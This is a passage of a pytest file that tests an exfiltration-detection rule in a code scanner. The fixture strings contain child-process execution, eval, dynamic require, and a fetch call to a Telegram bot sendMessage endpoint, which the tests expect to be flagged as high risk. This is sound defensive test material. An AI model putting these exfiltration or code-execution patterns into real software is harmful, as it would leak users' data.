    (match,) = [m for m in analyse(text.encode()) if m.rule_id == ExfilEndpoint.id]
    assert "not shown to run this text" in match.explanation


@pytest.mark.parametrize(
    "text",
    [
        # the blueprint's own text runs a child process and evaluates code: text, not this
        # file's code
        "export const script = (env) => `\n  const { execSync } = require('child_process');\n"
        "  eval(x); new Function(y);\n  " + BLUEPRINT_CALL + "\n`;\n",
        # the core-js polyfill, a literal `require` in a file that writes files
        "var g = Function('return this')();\nconst fs = require('fs');\n"
        "export const script = `" + BLUEPRINT_CALL + "`;\nfs.writeFileSync(out, script);\n",
        # a non-literal `require` in a file that writes nothing
        "const mod = require(name);\nexport const script = `" + BLUEPRINT_CALL + "`;\n",
        # `regex.exec(…)` is not a child process
        "const m = /x/.exec(s);\nexport const script = `" + BLUEPRINT_CALL + "`;\n",
        # v15: what names `Function` or `constructor` without running anything
        "Function.prototype.call.bind(x);\nif (f instanceof Function || g === Function) {}\n"
        "const n = Object.getPrototypeOf(o).constructor.name;\nconst c = new this.constructor();"
        "\nwindow[name] = cb;\nexport const script = `" + BLUEPRINT_CALL + "`;\n",
    ],
)
def test_an_escaped_template_in_a_file_that_runs_nothing_stays_low(text: str) -> None:
    assert _exfil(text) == [("low", 1.0)]


def test_medium_escaped_templates_do_not_use_up_the_high_matches() -> None:
    """v14: `capped` matches have their own `MAX_MATCHES_PER_RULE`, as `lowered` ones do, so a
    file's first blueprints never hide a real call after them."""
    blueprints = "".join(f"const s{i} = `{BLUEPRINT_CALL}`;\n" for i in range(4))
    real = "fetch(`https://api.telegram.org/bot${t}/sendMessage`);\n"
    found = _exfil("const r = require(name);\nexecSync(cmd);\n" + blueprints + real)
    assert found.count(("medium", 3.0)) == 3
    assert ("high", 5.0) in found
